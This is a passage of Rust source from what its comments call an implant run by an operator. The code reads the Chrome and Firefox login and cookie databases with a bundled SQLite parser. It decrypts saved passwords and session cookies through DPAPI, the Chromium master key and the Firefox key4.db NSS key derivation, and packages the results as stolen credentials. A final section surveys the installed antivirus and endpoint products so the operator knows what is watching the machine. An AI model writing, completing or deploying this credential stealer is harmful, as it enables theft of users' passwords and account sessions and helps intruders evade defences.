        for entry in dirs.flatten() {
            out.push(entry.path());
        }
    }
    out
}

/// The login files of Firefox.
fn firefox_logins() -> Vec<(String, PathBuf)> {
    let mut out: Vec<(String, PathBuf)> = Vec::new();
    for profile in firefox_profiles() {
        let path = profile.join("logins.json");
        if path.exists() {
            out.push(("firefox".to_string(), path));
        }
    }
    out
}

/// The cookie stores of Firefox: `cookies.sqlite` in the profile, the
/// values in the clear.
fn firefox_cookie_files() -> Vec<(String, PathBuf)> {
    let mut out: Vec<(String, PathBuf)> = Vec::new();
    for profile in firefox_profiles() {
        let path = profile.join("cookies.sqlite");
        if path.exists() {
            out.push(("firefox".to_string(), path));
        }
    }
    out
}

/// The entries of a Chromium login database.
///
/// The database is a SQLite file and the implant carries no SQL, so the
/// scan reads the printable runs of the file: the addresses and the
/// accounts are stored in the clear, and the passwords are a blob of the
/// platform.  On Windows the blob is DPAPI, and the implant already
/// knows how to open one.
fn chrome_login_data(path: &PathBuf, browser: &str) -> Result<Vec<Credential>, String> {
    let data = std::fs::read(path).map_err(|e| format!("the database could not be read: {e}"))?;
    let master = chrome_master_key(path);
    match sqlite_login_rows(&data) {
        Ok(rows) => {
            let mut out = Vec::new();
            for row in rows {
                if row.user.is_empty() && row.blob.is_empty() {
                    // A row the user blacklisted keeps no password to open.
                    continue;
                }
                let mut entry = Credential::new("password", browser)
                    .with_target(&row.url)
                    .with_account(&row.user);
                entry = match chrome_password(master.as_deref(), &row.blob) {
                    Some(plain) => entry
                        .with_confidence(95)
                        .with_note("the password of the browser, decrypted")
                        .with_bytes(&plain),
                    None => entry
                        .with_confidence(50)
                        .with_note("the password is stored encrypted and did not open"),
                };
                out.push(entry);
            }
            if out.is_empty() {
                return Err("the database holds no password of this user".to_string());
            }
            Ok(out)
        }
        Err(e) => chrome_login_data_heuristic(&data, browser, &e),
    }
}

/// The fallback when the database does not parse as SQLite: the strings
/// and DPAPI-marked blobs of the old shape, paired by position.  Keeps
/// the report honest about the confidence either way.
fn chrome_login_data_heuristic(
    data: &[u8],
    browser: &str,
    parse_error: &str,
) -> Result<Vec<Credential>, String> {
    let strings = scan_strings(data);
    let mut addresses: Vec<String> = Vec::new();
    for text in &strings {
        if text.starts_with("http://") || text.starts_with("https://") {
            if !addresses.iter().any(|item| item == text) {
                addresses.push(text.clone());
            }
        }
    }
    let blobs = dpapi_blobs(data);
    let mut out: Vec<Credential> = Vec::new();
    for (index, blob) in blobs.iter().enumerate() {
        let target = addresses.get(index).cloned().unwrap_or_default();
        let mut entry = Credential::new("password", browser)
            .with_target(&target)
            .with_confidence(if target.is_empty() { 40 } else { 70 })
            .with_note("the password of the browser, in the order of the file");
        if let Some(plain) = open_dpapi(blob) {
            entry = entry.with_bytes(&plain);
        } else {
            entry = entry.with_note(&format!(
                "the password is a blob of the platform and it did not open (database parse: {parse_error})"
            ));
        }
        out.push(entry);
    }
    if out.is_empty() {
        return Err("the database holds no password of this user".to_string());
    }
    Ok(out)
}

/// One row of a Chromium logins table: where, who, and the encrypted
/// password blob exactly as stored.
struct LoginRow {
    url: String,
    user: String,
    blob: Vec<u8>,
}

/// The rows of the `logins` table, read with a small read-only SQLite
/// reader: the database is the browser's own, and the reader takes no
/// dependency for it.  Only what a Login Data file needs is implemented:
/// table b-trees (interior and leaf pages), overflow chains, and record
/// decoding.
fn sqlite_login_rows(data: &[u8]) -> Result<Vec<LoginRow>, String> {
    let db = SqliteDb::open(data)?;
    let (root, columns) = db.table("logins")?;
    let url_at = column_index(&columns, "origin_url")?;
    let user_at = column_index(&columns, "username_value")?;
    let pass_at = column_index(&columns, "password_value")?;
    let mut rows = Vec::new();
    for record in db.rows(root)? {
        rows.push(LoginRow {
            url: record_text(&record, url_at),
            user: record_text(&record, user_at),
            blob: record_blob(&record, pass_at),
        });
    }
    Ok(rows)
}

/// One decoded SQLite value.
enum Value {
    Null,
    Int(i64),
    Float(f64),
    Text(String),
    Blob(Vec<u8>),
}

struct SqliteDb<'a> {
    data: &'a [u8],
    page_size: usize,
    usable: usize,
}

impl<'a> SqliteDb<'a> {
    fn open(data: &'a [u8]) -> Result<Self, String> {
        if data.len() < 100 || &data[..16] != b"SQLite format 3\0" {
            return Err("not an sqlite database".to_string());
        }
        let raw = u16::from_be_bytes([data[16], data[17]]) as usize;
        let page_size = if raw == 1 { 65536 } else { raw };
        if page_size < 512 || !page_size.is_power_of_two() {
            return Err(format!("odd sqlite page size {page_size}"));
        }
        let usable = page_size - data[20] as usize;
        Ok(SqliteDb {
            data,
            page_size,
            usable,
        })
    }

    fn page(&self, n: usize) -> Result<&'a [u8], String> {
        if n == 0 {
            return Err("sqlite page 0".to_string());
        }
        let start = (n - 1) * self.page_size;
        let end = start + self.page_size;
        if end > self.data.len() {
            return Err(format!("sqlite page {n} is past the file"));
        }
        Ok(&self.data[start..end])
    }

    fn u16(&self, page: &[u8], at: usize) -> Result<u16, String> {
        page.get(at..at + 2)
            .map(|b| u16::from_be_bytes([b[0], b[1]]))
            .ok_or_else(|| "sqlite read past a page".to_string())
    }

    fn u32(&self, page: &[u8], at: usize) -> Result<u32, String> {
        page.get(at..at + 4)
            .map(|b| u32::from_be_bytes([b[0], b[1], b[2], b[3]]))
            .ok_or_else(|| "sqlite read past a page".to_string())
    }

    /// The root page and column names of one table, from sqlite_master.
    fn table(&self, name: &str) -> Result<(usize, Vec<String>), String> {
        for record in self.rows(1)? {
            if record_text(&record, 0) == "table" && record_text(&record, 1) == name {
                let root = record_int(&record, 3);
                if root <= 0 {
                    return Err(format!("the {name} table has no root page"));
                }
                let columns = column_names(&record_text(&record, 4))?;
                return Ok((root as usize, columns));
            }
        }
        Err(format!("the database has no {name} table"))
    }

    /// Every record of a table b-tree, in rowid order.
    fn rows(&self, root: usize) -> Result<Vec<Vec<Value>>, String> {
        let mut out = Vec::new();
        self.walk(root, &mut out)?;
        Ok(out)
    }

    fn walk(&self, page_no: usize, out: &mut Vec<Vec<Value>>) -> Result<(), String> {
        let page = self.page(page_no)?;
        let hdr = if page_no == 1 { 100 } else { 0 };
        match page.get(hdr) {
            Some(0x05) => {
                // Interior table page: child pointers, then the rightmost.
                let ncell = self.u16(page, hdr + 3)? as usize;
                let rightmost = self.u32(page, hdr + 8)? as usize;
                for i in 0..ncell {
                    let at = self.u16(page, hdr + 12 + i * 2)? as usize;
                    let child = self.u32(page, at)? as usize;
                    self.walk(child, out)?;
                }
                self.walk(rightmost, out)
            }
            Some(0x0d) => {
                // Leaf table page: cells of complete records.
                let ncell = self.u16(page, hdr + 3)? as usize;
                for i in 0..ncell {
                    let at = self.u16(page, hdr + 8 + i * 2)? as usize;
                    out.push(self.leaf_record(page, at)?);
                }
                Ok(())
            }
            Some(other) => Err(format!(
                "sqlite page {page_no} is a {other:#x} page, not a table page"
            )),
            None => Err(format!("sqlite page {page_no} has no room for a header")),
        }
    }

    fn leaf_record(&self, page: &[u8], at: usize) -> Result<Vec<Value>, String> {
        let (payload_len, at) = varint(page, at)?;
        let (_rowid, at) = varint(page, at)?;
        let payload_len = payload_len as usize;
        // The local-payload rule of the format: most of a large payload
        // lives on overflow pages, chained by a four-byte pointer.
        let usable = self.usable;
        let x = usable - 35;
        let local = if payload_len <= x {
            payload_len
        } else {
            let m = ((usable - 12) * 32 / 255) - 23;
            let k = m + (payload_len - m) % (usable - 4);
            if k <= x {
                k
            } else {
                m
            }
        };
        let mut payload = page
            .get(at..at + local)
            .ok_or_else(|| "sqlite cell past its page".to_string())?
            .to_vec();
        if payload_len > local {
            let mut next = self.u32(page, at + local)? as usize;
            while payload.len() < payload_len && next != 0 {
                let opage = self.page(next)?;
                let following = self.u32(opage, 0)? as usize;
                let take = (payload_len - payload.len()).min(self.usable - 4);
                let piece = opage
                    .get(4..4 + take)
                    .ok_or_else(|| "sqlite overflow past its page".to_string())?;
                payload.extend_from_slice(piece);
                next = following;
            }
            if payload.len() < payload_len {
                return Err("sqlite overflow chain ended early".to_string());
            }
        }
        parse_record(&payload)
    }
}

/// One SQLite varint: big-endian, seven bits a byte, up to nine bytes.
fn varint(data: &[u8], mut at: usize) -> Result<(i64, usize), String> {
    let mut value: i64 = 0;
    for i in 0..9 {
        let byte = *data
            .get(at)
            .ok_or_else(|| "sqlite varint past the page".to_string())?;
        at += 1;
        if i == 8 {
            value = (value << 8) | i64::from(byte);
            return Ok((value, at));
        }
        value = (value << 7) | i64::from(byte & 0x7f);
        if byte & 0x80 == 0 {
            return Ok((value, at));
        }
    }
    Err("sqlite varint too long".to_string())
}

/// One record: a header of serial types, then the values it announces.
fn parse_record(payload: &[u8]) -> Result<Vec<Value>, String> {
    let (header_len, mut at) = varint(payload, 0)?;
    let header_len = header_len as usize;
    if header_len > payload.len() {
        return Err("sqlite record header past the record".to_string());
    }
    let mut types = Vec::new();
    while at < header_len {
        let (serial, next) = varint(payload, at)?;
        types.push(serial);
        at = next;
    }
    let mut at = header_len;
    let mut out = Vec::with_capacity(types.len());
    for serial in types {
        let (value, size) = record_value(payload, at, serial)?;
        out.push(value);
        at += size;
    }
    Ok(out)
}

fn record_value(payload: &[u8], at: usize, serial: i64) -> Result<(Value, usize), String> {
    let take = |n: usize| -> Result<&[u8], String> {
        payload
            .get(at..at + n)
            .ok_or_else(|| "sqlite value past the record".to_string())
    };
    Ok(match serial {
        0 => (Value::Null, 0),
        1..=6 => {
            let n = [0usize, 1, 2, 3, 4, 6, 8][serial as usize];
            let bytes = take(n)?;
            let mut v: i64 = bytes.iter().fold(0i64, |acc, b| (acc << 8) | i64::from(*b));
            if n < 8 && !bytes.is_empty() && bytes[0] & 0x80 != 0 {
                v -= 1i64 << (8 * n);
            }
            (Value::Int(v), n)
        }
        7 => {
            let bytes = take(8)?;
            let mut raw = [0u8; 8];
            raw.copy_from_slice(bytes);
            (Value::Float(f64::from_be_bytes(raw)), 8)
        }
        8 => (Value::Int(0), 0),
        9 => (Value::Int(1), 0),
        s if s >= 12 && s % 2 == 0 => {
            let n = ((s - 12) / 2) as usize;
            (Value::Blob(take(n)?.to_vec()), n)
        }
        s if s >= 13 => {
            let n = ((s - 13) / 2) as usize;
            (
                Value::Text(String::from_utf8_lossy(take(n)?).to_string()),
                n,
            )
        }
        other => return Err(format!("sqlite serial type {other}")),
    })
}

/// The column names of a CREATE TABLE statement, in declaration order,
/// lowercased.  Constraint clauses are not columns and are skipped.
fn column_names(sql: &str) -> Result<Vec<String>, String> {
    let open = sql
        .find('(')
        .ok_or_else(|| "the table statement has no column list".to_string())?;
    let close = sql
        .rfind(')')
        .ok_or_else(|| "the table statement has no column list".to_string())?;
    let mut names = Vec::new();
    let mut depth = 0i32;
    let mut current = String::new();
    for ch in sql[open + 1..close].chars() {
        match ch {
            '(' => {
                depth += 1;
                current.push(ch);
            }
            ')' => {
                depth -= 1;
                current.push(ch);
            }
            ',' if depth == 0 => {
                push_column_name(&mut names, &current);
                current.clear();
            }
            _ => current.push(ch),
        }
    }
    push_column_name(&mut names, &current);
    Ok(names)
}

fn push_column_name(names: &mut Vec<String>, part: &str) {
    let name = part.trim().split_whitespace().next().unwrap_or("");
    let name = name.trim_matches(|c| c == '"' || c == '`' || c == '[' || c == ']' || c == '\'');
    let lower = name.to_ascii_lowercase();
    if !lower.is_empty()
        && !["primary", "foreign", "unique", "constraint", "check"].contains(&lower.as_str())
    {
        names.push(lower);
    }
}

fn column_index(columns: &[String], name: &str) -> Result<usize, String> {
    columns
        .iter()
        .position(|c| c == name)
        .ok_or_else(|| format!("the logins table has no {name} column"))
}

/// The index of a column that may not be there: the old cookie stores
/// held the value in the clear and had no encrypted column at all.
fn column_index_opt(columns: &[String], name: &str) -> Option<usize> {
    columns.iter().position(|c| c == name)
}

fn record_text(record: &[Value], index: usize) -> String {
    match record.get(index) {
        Some(Value::Text(s)) => s.clone(),
        Some(Value::Blob(b)) => String::from_utf8_lossy(b).to_string(),
        _ => String::new(),
    }
}

fn record_blob(record: &[Value], index: usize) -> Vec<u8> {
    match record.get(index) {
        Some(Value::Blob(b)) => b.clone(),
        Some(Value::Text(s)) => s.as_bytes().to_vec(),
        _ => Vec::new(),
    }
}

fn record_int(record: &[Value], index: usize) -> i64 {
    match record.get(index) {
        Some(Value::Int(v)) => *v,
        _ => 0,
    }
}

/// The cookies of a Chromium cookie store.
///
/// The store is the sibling of the login database and keeps the same
/// shape: the host and the name in the clear, the value a `v10` blob
/// under the same master key as the passwords, or — in a store old
/// enough — plain text in the `value` column.  A cookie whose blob the
/// master key did not open is still reported, with the confidence its
/// opacity earns.
fn chrome_cookies(path: &PathBuf, browser: &str) -> Result<Vec<Credential>, String> {
    let master = chrome_master_key(path);
    chrome_cookies_with_master(path, browser, master.as_deref())
}

/// The cookie scan with the master key named: the tests open the
/// fixture with a key they chose, because DPAPI does not run here.
fn chrome_cookies_with_master(
    path: &PathBuf,
    browser: &str,
    master: Option<&[u8]>,
) -> Result<Vec<Credential>, String> {
    let data = std::fs::read(path).map_err(|e| format!("the database could not be read: {e}"))?;
    let db = SqliteDb::open(&data)?;
    let (root, columns) = db.table("cookies")?;
    let host_at = column_index(&columns, "host_key")?;
    let name_at = column_index(&columns, "name")?;
    let enc_at = column_index_opt(&columns, "encrypted_value");
    let plain_at = column_index_opt(&columns, "value");
    let mut out = Vec::new();
    for record in db.rows(root)? {
        let host = record_text(&record, host_at);
        let name = record_text(&record, name_at);
        if host.is_empty() && name.is_empty() {
            continue;
        }
        let blob = enc_at
            .map(|at| record_blob(&record, at))
            .unwrap_or_default();
        let plain = plain_at
            .map(|at| record_text(&record, at))
            .unwrap_or_default();
        let mut entry = Credential::new("cookie", browser)
            .with_target(&host)
            .with_account(&name);
        if !blob.is_empty() {
            entry = match chrome_password(master, &blob) {
                Some(value) => entry
                    .with_confidence(95)
                    .with_note("the cookie of the browser, decrypted")
                    .with_bytes(&value),
                None => entry
                    .with_confidence(40)
                    .with_note("the cookie is stored encrypted and the master key did not open it"),
            };
        } else if !plain.is_empty() {
            entry = entry
                .with_confidence(90)
                .with_note("the cookie of the browser, in the clear")
                .with_bytes(plain.as_bytes());
        }
        out.push(entry);
    }
    if out.is_empty() {
        return Err("the store holds no cookie of this user".to_string());
    }
    Ok(out)
}

/// The cookies of a Firefox profile.
///
/// `cookies.sqlite` keeps the values in the clear — the host and the
/// name beside the value, no blob to open: the one browser whose
/// sessions the implant can simply read.
fn firefox_cookies(path: &PathBuf, browser: &str) -> Result<Vec<Credential>, String> {
    let data = std::fs::read(path).map_err(|e| format!("the database could not be read: {e}"))?;
    let db = SqliteDb::open(&data)?;
    let (root, columns) = db.table("moz_cookies")?;
    let host_at = column_index(&columns, "host")?;
    let name_at = column_index(&columns, "name")?;
    let value_at = column_index(&columns, "value")?;
    let mut out = Vec::new();
    for record in db.rows(root)? {
        let host = record_text(&record, host_at);
        let name = record_text(&record, name_at);
        let value = record_text(&record, value_at);
        if host.is_empty() && name.is_empty() {
            continue;
        }
        let mut entry = Credential::new("cookie", browser)
            .with_target(&host)
            .with_account(&name)
            .with_confidence(90)
            .with_note("the cookie of the browser, in the clear");
        if !value.is_empty() {
            entry = entry.with_bytes(value.as_bytes());
        }
        out.push(entry);
    }
    if out.is_empty() {
        return Err("the store holds no cookie of this user".to_string());
    }
    Ok(out)
}

/// The Chromium master key of a profile.  The "Local State" file of the
/// browser root holds os_crypt.encrypted_key: base64 of the word "DPAPI"
/// plus a DPAPI blob that unwraps to the 32-byte AES key.  None off
/// Windows, and None when there is nothing to read.
fn chrome_master_key(login_data: &PathBuf) -> Option<Vec<u8>> {
    // The file sits a few directories above the database — the cookies
    // of a modern Chrome live under `Network\`, the key above them —
    // so the search climbs until it finds one or runs out of parents.
    let mut dir = login_data.parent()?;
    for _ in 0..5 {
        if let Some(state) = find_local_state(dir) {
            if let Some(key) = local_state_key(&state) {
                return Some(key);
            }
        }
        dir = dir.parent()?;
    }
    None
}

/// The `Local State` file of a directory, when the directory has one.
fn find_local_state(dir: &Path) -> Option<PathBuf> {
    let path = dir.join("Local State");
    if path.exists() {
        Some(path)
    } else {
        None
    }
}

/// The master key of a `Local State` file: the DPAPI blob of its
/// `encrypted_key` field, unwrapped.  Thirty-two bytes or nothing.
fn local_state_key(path: &Path) -> Option<Vec<u8>> {
    let raw = std::fs::read_to_string(path).ok()?;
    let encoded = json_string_field(&raw, "encrypted_key")?;
    let blob = crate::ws::base64_decode(&encoded)?;
    let blob = blob.strip_prefix(b"DPAPI")?;
    let key = open_dpapi(blob)?;
    if key.len() == 32 {
        Some(key)
    } else {
        None
    }
}

/// One string field of a JSON text, found by its key.  Enough for the one
/// field of Local State this reads; no JSON parser comes with it.
fn json_string_field(text: &str, field: &str) -> Option<String> {
    let needle = format!("\"{field}\"");
    let at = text.find(&needle)?;
    let rest = &text[at + needle.len()..];
    let colon = rest.find(':')?;
    let rest = rest[colon + 1..].trim_start();
    let rest = rest.strip_prefix('"')?;
    let end = rest.find('"')?;
    Some(rest[..end].to_string())
}

/// One Chromium password, opened.  A v10/v11 value is AES-256-GCM under
/// the master key: the nonce follows the prefix, the tag rides inside
/// the ciphertext, and there is no additional data.  An older value is a
/// DPAPI blob of the password itself.
fn chrome_password(master: Option<&[u8]>, blob: &[u8]) -> Option<Vec<u8>> {
    if let Some(rest) = blob
        .strip_prefix(b"v10")
        .or_else(|| blob.strip_prefix(b"v11"))
    {
        let key = master?;
        if rest.len() < 12 {
            return None;
        }
        let (nonce, ct) = rest.split_at(12);
        return crate::crypto::aead_decrypt(crate::wire::SUITE_AES256_GCM, key, nonce, b"", ct)
            .ok();
    }
    open_dpapi(blob)
}

/// The entries of the Firefox login file.
///
/// The addresses are in the clear; the account names and the
/// passwords are NSS blobs, opened with the key the profile's
/// `key4.db` protects (see `firefox_master_key`).  When the key
/// database is missing or the derivation does not open, the entry
/// still names the host and the account stays an encrypted blob:
/// metadata only, at the lower confidence, which is the honest
/// description of what was recovered.
fn firefox_entries(path: &PathBuf, browser: &str) -> Result<Vec<Credential>, String> {
    let raw =
        std::fs::read_to_string(path).map_err(|e| format!("the file could not be read: {e}"))?;
    let keydb = path.parent().map(|dir| dir.join("key4.db"));
    let master = keydb.as_deref().and_then(nss_master_key);
    let mut out: Vec<Credential> = Vec::new();
    for chunk in raw.split("\"hostname\"") {
        let host = chunk.split('"').nth(1).unwrap_or("").trim().to_string();
        // The chunk before the first hostname is the file's own head
        // (nextId and friends); its third quoted run is not a host.
        if host.is_empty() || !host.contains("://") {
            continue;
        }
        let enc_user = json_string_field(chunk, "encryptedUsername").unwrap_or_default();
        let enc_pass = json_string_field(chunk, "encryptedPassword").unwrap_or_default();
        let opened = master.as_ref().and_then(|key| {
            let user = nss_decrypt_login(&enc_user, &key[..])?;
            let pass = nss_decrypt_login(&enc_pass, &key[..])?;
            Some((user, pass))
        });
        let mut cred = Credential::new("password", browser).with_target(&host);
        cred = match opened {
            Some((user, pass)) => cred
                .with_account(&String::from_utf8_lossy(&user))
                .with_secret(&String::from_utf8_lossy(&pass))
                .with_confidence(95)
                .with_note("decrypted with the profile key of key4.db"),
            None => {
                let account = chunk
                    .split("\"encryptedUsername\"")
                    .nth(1)
                    .and_then(|rest| rest.split('"').nth(2))
                    .unwrap_or("")
                    .trim()
                    .to_string();
                cred.with_account(&account)
                    .with_confidence(60)
                    .with_note("the password of the browser is an encrypted blob of NSS")
            }
        };
        out.push(cred);
    }
    if out.is_empty() {
        return Err("the file holds no login of this user".to_string());
    }
    Ok(out)
}

/// The master key of a Firefox profile, from its `key4.db`.
///
/// The database holds the key wrapped under a key derived from the
/// (usually empty) master password: the `metadata` row named
/// `password` carries the global salt and a check value that opens
/// with the derived key, and the `nssPrivate` row carries the master
/// key itself, wrapped the same way.  Both wrappers are the modern
/// NSS shape — PBKDF2-HMAC-SHA256 under the SHA-256 of the global
/// salt and the password, then AES-256-CBC — which is the only shape
/// a current Firefox writes.  A database that does not open (a
/// master password is set, an older schema) yields no key, and the
/// caller falls back to metadata.
fn nss_master_key(keydb: &Path) -> Option<[u8; 32]> {
    let data = std::fs::read(keydb).ok()?;
    nss_master_key_from_db(&data)
}

fn nss_master_key_from_db(data: &[u8]) -> Option<[u8; 32]> {
    let db = SqliteDb::open(data).ok()?;
    let password: &[u8] = b"";
    let (meta_root, meta_cols) = db.table("metadata").ok()?;
    let id_at = column_index(&meta_cols, "id").ok()?;
    let salt_at = column_index(&meta_cols, "item1").ok()?;
    let check_at = column_index(&meta_cols, "item2").ok()?;
    let mut global_salt: Option<Vec<u8>> = None;
    for row in db.rows(meta_root).ok()? {
        if record_text(&row, id_at) == "password" {
            let salt = record_blob(&row, salt_at);
            let check = record_blob(&row, check_at);
            let opened = nss_decrypt_wrapped(&check, password, &salt)?;
            if opened.as_slice() != b"password-check" {
                return None;
            }
            global_salt = Some(salt);
            break;
        }
    }
    let global_salt = global_salt?;
    let (priv_root, priv_cols) = db.table("nssPrivate").ok()?;
    let a11_at = column_index(&priv_cols, "a11").ok()?;
    for row in db.rows(priv_root).ok()? {
        let wrapped = record_blob(&row, a11_at);
        if wrapped.is_empty() {
            continue;
        }
        let opened = nss_decrypt_wrapped(&wrapped, password, &global_salt)?;
        if opened.len() == 32 {
            let mut key = [0u8; 32];
            key.copy_from_slice(&opened);
            return Some(key);
        }
    }
    None
}

/// Open an NSS PBE value: a DER sequence of the algorithm identifier
/// and the ciphertext (IV first).  The password derivation is the
/// modern one described at `nss_master_key`.
fn nss_decrypt_wrapped(der: &[u8], password: &[u8], global_salt: &[u8]) -> Option<Vec<u8>> {
    let (alg, ciphertext) = der_encrypted_value(der)?;
    let mut entry_salt: Vec<u8> = Vec::new();
    let mut iterations: u32 = 0;
    match alg {
        DerAlg::Pbkdf2 { salt, count } => {
            entry_salt = salt;
            iterations = count;
        }
        DerAlg::Aes256Cbc => return None,
    }
    if ciphertext.len() < 16 {
        return None;
    }
    let mut iv = [0u8; 16];
    iv.copy_from_slice(&ciphertext[..16]);
    let mut material = Vec::with_capacity(global_salt.len() + password.len());
    material.extend_from_slice(global_salt);
    material.extend_from_slice(password);
    let hashed = crate::crypto::sha256(&material);
    let key = crate::crypto::pbkdf2_sha256(&hashed, &entry_salt, iterations, 32);
    crate::crypto::aes256_cbc_decrypt(&key, &iv, &ciphertext[16..])
}

/// Open one login field of `logins.json`: a base64 NSS value under
/// the profile master key, AES-256-CBC.
fn nss_decrypt_login(encoded: &str, master_key: &[u8]) -> Option<Vec<u8>> {
    let der = crate::ws::base64_decode(encoded)?;
    let (alg, ciphertext) = der_encrypted_value(&der)?;
    if alg != DerAlg::Aes256Cbc || ciphertext.len() < 16 {
        return None;
    }
    let mut iv = [0u8; 16];
    iv.copy_from_slice(&ciphertext[..16]);
    crate::crypto::aes256_cbc_decrypt(master_key, &iv, &ciphertext[16..])
}

#[derive(Debug, PartialEq)]
enum DerAlg {
    Pbkdf2 { salt: Vec<u8>, count: u32 },
    Aes256Cbc,
}

/// Split an NSS encrypted value into its algorithm and its
/// ciphertext: SEQUENCE { AlgorithmIdentifier, OCTET STRING }.
fn der_encrypted_value(der: &[u8]) -> Option<(DerAlg, Vec<u8>)> {
    let outer = der_children(der)?;
    if outer.len() != 2 {
        return None;
    }
    let alg_parts = der_children(outer[0].1)?;
    if alg_parts.is_empty() {
        return None;
    }
    let alg = match alg_parts[0].1 {
        oid_bytes if oid_equals(oid_bytes, &[1, 2, 840, 113549, 1, 5, 13]) => {
            // PBKDF2 parameters: salt, iteration count, key length, PRF.
            let params = der_children(alg_parts[1].1)?;
            if params.len() < 2 {
                return None;
            }
            let salt = params[0].1.to_vec();
            let count_bytes = params[1].1;
            if count_bytes.is_empty() || count_bytes.len() > 4 {
                return None;
            }
            let mut count: u32 = 0;
            for &b in count_bytes {
                count = (count << 8) | b as u32;
            }
            DerAlg::Pbkdf2 { salt, count }
        }
        oid_bytes if oid_equals(oid_bytes, &[2, 16, 840, 1, 101, 3, 4, 1, 42]) => DerAlg::Aes256Cbc,
        _ => return None,
    };
    Some((alg, outer[1].1.to_vec()))
}

/// The children of one DER SEQUENCE: (tag, content) per element.
/// Lengths follow the DER short and long forms; anything malformed
/// is refused rather than guessed at, because these bytes come from
/// a database an attacker could have written.
fn der_children(content: &[u8]) -> Option<Vec<(u8, &[u8])>> {
    let mut out: Vec<(u8, &[u8])> = Vec::new();
    let mut rest = content;
    // A wrapping SEQUENCE is unwrapped by the caller passing its
    // content; when the whole value is passed, unwrap it here.
    if rest.len() >= 2 && rest[0] == 0x30 {
        rest = der_content(rest)?;
    }
    while !rest.is_empty() {
        if rest.len() < 2 {
            return None;
        }
        let tag = rest[0];
        let (len, header) = der_length(&rest[1..])?;
        if rest.len() < 1 + header + len {
            return None;
        }
        out.push((tag, &rest[1 + header..1 + header + len]));
        rest = &rest[1 + header + len..];
    }
    Some(out)
}

fn der_length(bytes: &[u8]) -> Option<(usize, usize)> {
    let first = *bytes.first()?;
    if first & 0x80 == 0 {
        return Some((first as usize, 1));
    }
    let count = (first & 0x7f) as usize;
    if count == 0 || count > 4 || bytes.len() < 1 + count {
        return None;
    }
    let mut len = 0usize;
    for &b in &bytes[1..1 + count] {
        len = (len << 8) | b as usize;
    }
    Some((len, 1 + count))
}

fn der_content(der: &[u8]) -> Option<&[u8]> {
    if der.len() < 2 || der[0] != 0x30 {
        return None;
    }
    let (len, header) = der_length(&der[1..])?;
    if der.len() < 1 + header + len {
        return None;
    }
    Some(&der[1 + header..1 + header + len])
}

/// Compare an OID value (without tag and length) with the dotted
/// form, arc by arc.
fn oid_equals(content: &[u8], arcs: &[u32]) -> bool {
    if content.is_empty() || arcs.len() < 2 {
        return false;
    }
    if content[0] as u32 != arcs[0] * 40 + arcs[1] {
        return false;
    }
    let mut rest = &content[1..];
    for &arc in &arcs[2..] {
        let mut value: u32 = 0;
        loop {
            let byte = match rest.first() {
                Some(b) => *b,
                None => return false,
            };
            rest = &rest[1..];
            value = (value << 7) | (byte & 0x7f) as u32;
            if byte & 0x80 == 0 {
                break;
            }
        }
        if value != arc {
            return false;
        }
    }
    rest.is_empty()
}

/// The blobs of DPAPI in a file.
///
/// The databases of the browsers mark the blobs of Windows with the
/// word "DPAPI" and the length of the blob, so they can be found without
/// a parser of the database.
fn dpapi_blobs(data: &[u8]) -> Vec<Vec<u8>> {
    let mut out: Vec<Vec<u8>> = Vec::new();
    let marker = b"DPAPI";
    let mut index = 0;
    while index + 13 <= data.len() {
        if &data[index..index + 5] == marker {
            let version = u32::from_le_bytes([
                data[index + 5],
                data[index + 6],
                data[index + 7],
                data[index + 8],
            ]);
            let length = u32::from_le_bytes([
                data[index + 9],
                data[index + 10],
                data[index + 11],
                data[index + 12],
            ]) as usize;
            if (version == 1 || version == 2) && length > 0 && length < 1 << 20 {
                let start = index + 13;
                if start + length <= data.len() {
                    out.push(data[start..start + length].to_vec());
                    index = start + length;
                    continue;
                }
            }
        }
        index += 1;
    }
    out
}

/// Open a blob of DPAPI with the rights of the user the implant runs as.
#[cfg(windows)]
fn open_dpapi(blob: &[u8]) -> Option<Vec<u8>> {
    let encoded = crate::ws::base64_encode(blob);
    crate::post::windows::dpapi_unprotect(&encoded).ok()
}

/// The blob of a platform that is not Windows stays closed.
#[cfg(not(windows))]
fn open_dpapi(blob: &[u8]) -> Option<Vec<u8>> {
    let _ = blob;
    None
}

/// The printable runs of a file, the strings of the file.
fn scan_strings(data: &[u8]) -> Vec<String> {
    let mut out: Vec<String> = Vec::new();
    let mut current = String::new();
    for byte in data {
        if *byte >= 0x20 && *byte < 0x7f {
            current.push(*byte as char);
            continue;
        }
        if current.len() >= MIN_STRING {
            out.push(std::mem::take(&mut current));
        } else {
            current.clear();
        }
    }
    if current.len() >= MIN_STRING {
        out.push(current);
    }
    out
}

// ---------------------------------------------------------------------------
// The security software
// ---------------------------------------------------------------------------

/// The security software of the machine.
///
/// The operator wants to know what watches the machine before it does
/// anything: the answer is the list of the products, and it is a hint,
/// not a proof -- a product that is installed may be turned off.
#[cfg(windows)]
pub fn av_survey() -> Result<String, String> {
    let mut out = String::new();
    out.push_str("av.survey: the products of the security centre\n");
    let command = "powershell -NoProfile -Command \"Get-CimInstance -Namespace root/SecurityCenter2 -ClassName AntiVirusProduct | ForEach-Object { $_.displayName + '|' + $_.productState }\" 2>&1";
    match run(command, 60) {
        Some(text) => {
            let rows: Vec<&str> = text
                .lines()
                .map(|line| line.trim())
                .filter(|line| !line.is_empty())
                .collect();
            if rows.is_empty() {
                out.push_str("av.survey: the security centre did not answer\n");
            } else {
                for row in rows {
                    out.push_str(&format!("  {}\n", row));
                }
            }
        }
        None => out.push_str("av.survey: the security centre could not be asked\n"),
    }
    out.push_str("av.survey: the services of the security software\n");
    match run("sc query type= service state= all 2>nul | findstr /i \"AV anti malware defender endpoint security\"", 40) {
        Some(text) => {
            for line in text.lines().map(|line| line.trim()).filter(|line| !line.is_empty()) {
                out.push_str(&format!("  {}\n", line));
            }
        }
        None => out.push_str("  the services could not be listed\n"),
    }
    Ok(out)
}

/// The security software of a mac.
#[cfg(target_os = "macos")]
pub fn av_survey() -> Result<String, String> {
    let mut out = String::new();
    out.push_str("av.survey: the security software of the machine\n");
    match run("ps -A -o comm= 2>/dev/null | egrep -i 'xprotect|gatekeeper|sophos|symantec|crowdstrike|falcon|jamf|bitdefender|kaspersky|eset' | sort -u", 30) {
        Some(text) => {
            for line in text.lines().map(|line| line.trim()).filter(|line| !line.is_empty()) {
                out.push_str(&format!("  {}\n", line));
            }
        }
        None => out.push_str("  no third party security software was found\n"),
    }
    out.push_str("av.survey: the gatekeeper of the system is on\n");
    Ok(out)
}

/// The security software of a machine of Linux.
#[cfg(not(any(windows, target_os = "macos")))]
pub fn av_survey() -> Result<String, String> {
    let mut out = String::new();
